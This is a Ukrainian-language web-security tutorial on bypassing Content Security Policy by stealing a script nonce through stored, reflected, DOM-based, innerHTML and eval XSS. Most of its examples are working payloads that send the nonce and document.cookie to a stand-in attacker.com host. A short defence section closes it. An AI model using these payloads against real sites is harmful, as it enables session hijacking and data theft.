**Викрадення `nonce` через XSS**  
Якщо на сайті вже є XSS, можна просто отримати `nonce` і використати його для виконання власного коду.  

**Приклад атаки**  
```javascript
const nonce = document.querySelector("script[nonce]")?.getAttribute("nonce");
fetch("https://attacker.com/log?nonce=" + nonce);
```
 **Що відбувається?**  
- Цей скрипт шукає `nonce` у тегах `<script>` і відправляє його на сервер атакуючого.  
- Потім цей `nonce` можна використати у власному `<script nonce="..." >` для обходу CSP.  

**Атакуючий може вставити цей скрипт у місце, де він може виконати **XSS-ін'єкцію**.



 ВАРІАНТИ
 **********************

**1. Stored XSS (Збережений XSS)**  
Якщо сайт дозволяє зберігати введені користувачами дані (наприклад, у коментарях, відгуках, профілях), атакуючий може вставити цей код у поле, яке потім відобразиться в браузері жертви.  

**Приклад атаки:**  
Жертва відкриває сторінку, яка містить XSS-пейлоад:  
```html
<script>
   const nonce = document.querySelector("script[nonce]")?.getAttribute("nonce");
   fetch("https://attacker.com/log?nonce=" + nonce);
</script>
```
✅ Якщо сайт має XSS-вразливість у введених даних, браузер жертви виконає цей код, а `nonce` буде відправлено атакуючому.  

---


 **2. Reflected XSS (Відбитий XSS)**  
Якщо сайт відображає введені користувачем параметри з URL без належного екранування, атакуючий може передати жертві шкідливе посилання.  

**Приклад атаки:**  
```html
https://target.com/search?q=<script>const nonce = document.querySelector("script[nonce]")?.getAttribute("nonce");fetch("https://attacker.com/log?nonce=" + nonce);</script>
```
✅ Якщо жертва відкриє це посилання, сайт відобразить XSS-пейлоад, виконає код і відправить `nonce` атакуючому.  

---


 **3. DOM-based XSS (DOM-маніпуляції)**  
Якщо сайт вставляє введені користувачем дані в DOM без перевірки, XSS може спрацювати прямо в браузері жертви.  

**Приклад атаки:**  
```html
https://target.com/#<script>const nonce = document.querySelector("script[nonce]")?.getAttribute("nonce");fetch("https://attacker.com/log?nonce=" + nonce);</script>
```
✅ Якщо сайт обробляє фрагменти URL (`window.location.hash`) без перевірки, браузер може виконати цей код.  

---


 **4. Через вразливі бібліотеки (Third-party XSS)**  
Якщо сайт використовує застарілі або вразливі JavaScript-бібліотеки (наприклад, jQuery 1.x), атакуючий може виконати XSS через маніпуляцію DOM.  

**Приклад атаки через `innerHTML`:**  
```html
<input id="userInput" value='<script>const nonce = document.querySelector("script[nonce]")?.getAttribute("nonce");fetch("https://attacker.com/log?nonce=" + nonce);</script>'>
<script>
   document.getElementById("output").innerHTML = document.getElementById("userInput").value;
</script>
```
✅ Якщо сайт використовує `innerHTML`, він може вставити XSS без екранування.  

---


 **5. Через вразливий JavaScript-код (Self-XSS / JS Injection)**  
Якщо сайт дозволяє вводити код у консоль або працює з небезпечними API (`eval`, `setTimeout`, `setInterval`), атакуючий може використати це для крадіжки `nonce`.  

**Приклад атаки через `eval`:**  
```javascript
eval("fetch('https://attacker.com/log?nonce=' + document.querySelector('script[nonce]')?.getAttribute('nonce'))");
```
✅ Якщо код виконується в контексті сайту, `nonce` буде вкрадений.  

---

 **Що робити після крадіжки `nonce`?**  
Після того як атакуючий отримав `nonce`, він може:  
1. **Вставити власний скрипт із правильним `nonce`**, обійшовши CSP.  
2. **Виконати шкідливий JavaScript-код** (наприклад, крадіжка `cookies`, токенів, введених даних).  

**Приклад вставки XSS зі зламаним `nonce`:**  
```html
<script nonce="Вкрадений_nonce">
   fetch("https://attacker.com/steal?cookies=" + document.cookie);
</script>
```

---

## **Як захиститися?**  
✅ **Генерувати унікальний `nonce` для кожного запиту** (не дозволяти його повторне використання).  
✅ **Використовувати `strict-dynamic` в CSP** обережно, щоб уникнути неконтрольованого додавання скриптів.  
✅ **Захищатися від XSS:**  
  - Використовувати **Content Security Policy (CSP)**.  
  - Фільтрувати та екранувати введені дані (`escape`, `sanitize`).  
  - Використовувати **`HttpOnly` та `Secure` cookies**, щоб зменшити ризик викрадення сесій.  

---

 **Висновок:**  
Атакуючий може вставити цей XSS-скрипт **там, де можлива XSS-ін'єкція** (Stored, Reflected, DOM-based XSS). Якщо `nonce` статичний або повторно використовується, його можна вкрасти і вставити в шкідливий скрипт для обходу CSP.
